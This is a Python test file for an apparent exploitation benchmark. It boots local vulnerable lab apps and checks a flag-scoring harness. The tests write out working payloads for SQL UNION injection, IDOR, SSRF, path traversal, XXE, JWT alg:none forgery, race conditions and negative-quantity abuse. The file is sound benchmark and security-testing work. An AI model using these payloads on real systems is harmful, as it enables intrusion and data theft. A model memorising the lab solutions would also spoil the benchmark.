"""Tests for the flag-oracle benchmark pack + harness.

Two layers:
  * TestLabsAreReal boots each stdlib lab app and proves the flag is reachable ONLY via its intended
    vuln (the benign path is clean) — so the benchmark measures exploitation, not a freebie.
  * TestHarness exercises mint -> capture -> score offline (no docker/engine): a flag is credited only
    when it literally appears in the engagement tree, and the scores are pinned.
"""
import itertools
import json
import os
import pathlib
import socket
import subprocess
import sys
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.parse
import urllib.request

ROOT = pathlib.Path(__file__).resolve().parent.parent.parent
APPS = ROOT / "benchmark" / "flag-oracle-labs" / "apps"
HARNESS = ROOT / "scripts" / "flag_oracle.py"
FLAG = "flag{TEST_0123456789abcdef}"


def _free_port() -> int:
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


def _get(url: str, headers=None, timeout=5) -> str:
    req = urllib.request.Request(url, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", "replace")


def _post(url: str, data: bytes, headers=None, timeout=5) -> str:
    req = urllib.request.Request(url, data=data, headers=headers or {}, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", "replace")


def _boot(slug: str, port: int, extra_env=None):
    env = dict(os.environ, RS_FLAG=FLAG, PORT=str(port))
    if extra_env:
        env.update(extra_env)
    p = subprocess.Popen([sys.executable, str(APPS / slug / "app.py")], env=env,
                         stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    for _ in range(80):
        try:
            _get(f"http://127.0.0.1:{port}/healthz", timeout=0.5)
            return p
        except Exception:
            if p.poll() is not None:
                break
            time.sleep(0.1)
    p.terminate()
    raise RuntimeError(f"lab {slug} did not become healthy on :{port}")


class TestLabsAreReal(unittest.TestCase):
    """Each lab's flag is behind its vuln and NOWHERE else."""

    def test_sqli_flag_only_via_union(self):
        port = _free_port()
        p = _boot("sqli", port)
        try:
            base = f"http://127.0.0.1:{port}"
            self.assertNotIn(FLAG, _get(f"{base}/search?q=Mug"))  # benign search is clean
            payload = urllib.parse.quote("x' UNION SELECT value, label FROM secrets -- ")
            self.assertIn(FLAG, _get(f"{base}/search?q={payload}"))  # UNION injection yields it
        finally:
            p.terminate()

    def test_idor_flag_only_via_cross_object(self):
        port = _free_port()
        p = _boot("idor", port)
        try:
            base = f"http://127.0.0.1:{port}"
            self.assertNotIn(FLAG, _get(f"{base}/api/notes/1", headers={"X-User": "1"}))  # own note
            self.assertIn(FLAG, _get(f"{base}/api/notes/2", headers={"X-User": "1"}))      # admin note
        finally:
            p.terminate()

    def test_ssrf_flag_only_via_internal_fetch(self):
        port = _free_port()
        internal = _free_port()
        p = _boot("ssrf", port, extra_env={"INTERNAL_PORT": str(internal)})
        try:
            base = f"http://127.0.0.1:{port}"
            self.assertNotIn(FLAG, _get(f"{base}/"))  # index is clean
            target = urllib.parse.quote(f"http://127.0.0.1:{internal}/flag")
            self.assertIn(FLAG, _get(f"{base}/fetch?url={target}"))  # SSRF to internal yields it
        finally:
            p.terminate()

    def test_pathtrav_flag_only_via_traversal(self):
        port = _free_port()
        p = _boot("pathtrav", port)
        try:
            base = f"http://127.0.0.1:{port}"
            self.assertNotIn(FLAG, _get(f"{base}/download?file=readme.txt"))  # in-root is clean
            esc = urllib.parse.quote("../secret/flag.txt")
            self.assertIn(FLAG, _get(f"{base}/download?file={esc}"))  # traversal escapes the root
        finally:
            p.terminate()

    def test_xxe_flag_only_via_external_entity(self):
        port = _free_port()
        p = _boot("xxe", port)
        try:
            base = f"http://127.0.0.1:{port}"
            self.assertNotIn(FLAG, _post(f"{base}/parse", b"<note>hello</note>"))  # plain doc is clean
            xml = (b'<?xml version="1.0"?><!DOCTYPE note [<!ENTITY xxe SYSTEM '
                   b'"file:///flag.txt">]><note>&xxe;</note>')
            self.assertIn(FLAG, _post(f"{base}/parse", xml))  # external entity reads the file
        finally:
            p.terminate()

    def test_jwt_flag_only_via_alg_none(self):
        import base64
        def b64u(raw):
            return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()
        port = _free_port()
        p = _boot("jwt", port)
        try:
            base = f"http://127.0.0.1:{port}"
            guest = json.loads(_get(f"{base}/login"))["token"]
            self.assertNotIn(FLAG, _get(f"{base}/admin", headers={"Authorization": f"Bearer {guest}"}))
            forged = (b64u(b'{"alg":"none","typ":"JWT"}') + "."
                      + b64u(b'{"user":"x","role":"admin"}') + ".")
            self.assertIn(FLAG, _get(f"{base}/admin", headers={"Authorization": f"Bearer {forged}"}))
        finally:
            p.terminate()

    def test_exposed_flag_only_via_hidden_endpoint(self):
        port = _free_port()
        p = _boot("exposed", port)
        try:
            base = f"http://127.0.0.1:{port}"
            self.assertNotIn(FLAG, _get(f"{base}/"))  # linked surface is clean
            self.assertIn("internal-backup", _get(f"{base}/robots.txt"))  # the discovery hint
            self.assertIn(FLAG, _get(f"{base}/internal-backup/config.json"))  # the unlinked backup
        finally:
            p.terminate()

    def test_race_flag_only_via_toctou(self):
        # a serial single redeem never crosses the single-use limit
        port = _free_port()
        p = _boot("race", port)
        try:
            base = f"http://127.0.0.1:{port}"
            _post(f"{base}/redeem?code=GOLDEN-2026", b"")
            self.assertNotIn(FLAG, _get(f"{base}/balance"))
        finally:
            p.terminate()
        # concurrent redeems win the race and over-credit
        port = _free_port()
        p = _boot("race", port)
        try:
            base = f"http://127.0.0.1:{port}"

            def fire():
                try:
                    _post(f"{base}/redeem?code=GOLDEN-2026", b"")
                except Exception:
                    pass
            ts = [threading.Thread(target=fire) for _ in range(4)]
            for t in ts:
                t.start()
            for t in ts:
                t.join()
            self.assertIn(FLAG, _get(f"{base}/balance"))
        finally:
            p.terminate()

    def test_bizlogic_flag_only_via_negative_qty(self):
        port = _free_port()
        p = _boot("bizlogic", port)
        try:
            base = f"http://127.0.0.1:{port}"
            honest = json.dumps({"cart": [{"sku": "vip", "qty": 1}]}).encode()
            self.assertNotIn(FLAG, _post(f"{base}/checkout", honest))  # vip alone is unaffordable
            abuse = json.dumps({"cart": [{"sku": "vip", "qty": 1},
                                         {"sku": "lamp", "qty": -8}]}).encode()
            self.assertIn(FLAG, _post(f"{base}/checkout", abuse))  # negative qty drops the total
        finally:
            p.terminate()


class TestHarness(unittest.TestCase):
    def setUp(self):
        sys.path.insert(0, str(ROOT / "scripts"))
        import flag_oracle  # noqa: E402
        import benchmark  # noqa: E402
        self.fo = flag_oracle
        self.b = benchmark

    _LABS = {"sqli", "idor", "ssrf", "pathtrav", "xxe", "jwt", "exposed", "race", "bizlogic"}

    def _minted_state(self, tmp: pathlib.Path):
        cnt = itertools.count()
        suite = self.b.load_import_suite(str(self.fo.SUITE))
        stamped, flag_map = self.b.mint_suite_flags(suite, minter=lambda: f"{next(cnt):04d}")
        sp = tmp / "state.json"
        sp.write_text(json.dumps({"minted_suite": stamped, "flag_map": flag_map}), encoding="utf-8")
        return sp, flag_map

    def test_mint_covers_every_lab_with_fresh_distinct_flags(self):
        suite = self.b.load_import_suite(str(self.fo.SUITE))
        _, flag_map = self.b.mint_suite_flags(suite)
        self.assertEqual(set(flag_map), self._LABS)
        self.assertEqual(len(set(flag_map.values())), len(self._LABS))  # distinct
        self.assertTrue(all(v.startswith("flag{") for v in flag_map.values()))

    def test_capture_credits_only_literally_recovered_flags(self):
        with tempfile.TemporaryDirectory() as d:
            tmp = pathlib.Path(d)
            sp, fm = self._minted_state(tmp)
            total = len(self._LABS)
            eng = tmp / "eng"
            (eng / "sqli").mkdir(parents=True)
            (eng / "runtime").mkdir(parents=True)
            # the run recovered sqli (in a finding) + ssrf (in the run log); none of the others
            (eng / "sqli" / "findings.json").write_text(
                json.dumps([{"evidence": [{"note": f"dumped {fm['sqli']}"}]}]), encoding="utf-8")
            (eng / "runtime" / "autorun.jsonl").write_text(
                f'{{"text": "fetched {fm["ssrf"]}"}}\n', encoding="utf-8")
            res = self.fo.capture(eng, state_path=sp)
            self.assertEqual(res["overall"],
                             {"solved": 2, "total": total, "recall": round(2 / total, 4)})
            self.assertEqual(res["captured_tasks"], ["sqli", "ssrf"])
            self.assertEqual(res["contamination"], "resistant")
            self.assertNotIn("precision", res)  # recall-only

    def test_capture_empty_engagement_scores_zero(self):
        with tempfile.TemporaryDirectory() as d:
            tmp = pathlib.Path(d)
            sp, _ = self._minted_state(tmp)
            eng = tmp / "eng"
            (eng / "runtime").mkdir(parents=True)
            (eng / "runtime" / "autorun.jsonl").write_text('{"noise": "none"}\n', encoding="utf-8")
            res = self.fo.capture(eng, state_path=sp)
            self.assertEqual(res["overall"]["solved"], 0)
            self.assertEqual(res["captured_tasks"], [])

    def test_baseline_is_written_contamination_resistant(self):
        with tempfile.TemporaryDirectory() as d:
            tmp = pathlib.Path(d)
            sp, fm = self._minted_state(tmp)
            eng = tmp / "eng"
            (eng / "runtime").mkdir(parents=True)
            (eng / "runtime" / "autorun.jsonl").write_text(f'{{"t":"{fm["idor"]}"}}\n', encoding="utf-8")
            # redirect the module BASELINE to the temp dir so the real baseline isn't touched
            orig = self.fo.BASELINE
            self.fo.BASELINE = tmp / "flag-oracle-labs.json"
            try:
                self.fo.capture(eng, state_path=sp, baseline=True, provenance="unit")
                bl = json.loads(self.fo.BASELINE.read_text(encoding="utf-8"))
            finally:
                self.fo.BASELINE = orig
            self.assertEqual(bl["contamination"], "resistant")
            self.assertEqual(bl["provenance"], "unit")
            self.assertEqual(bl["captured_tasks"], ["idor"])

    def test_selftest_subprocess_passes(self):
        r = subprocess.run([sys.executable, str(HARNESS), "--selftest"],
                           capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("selftest: OK", r.stdout)


if __name__ == "__main__":
    unittest.main()
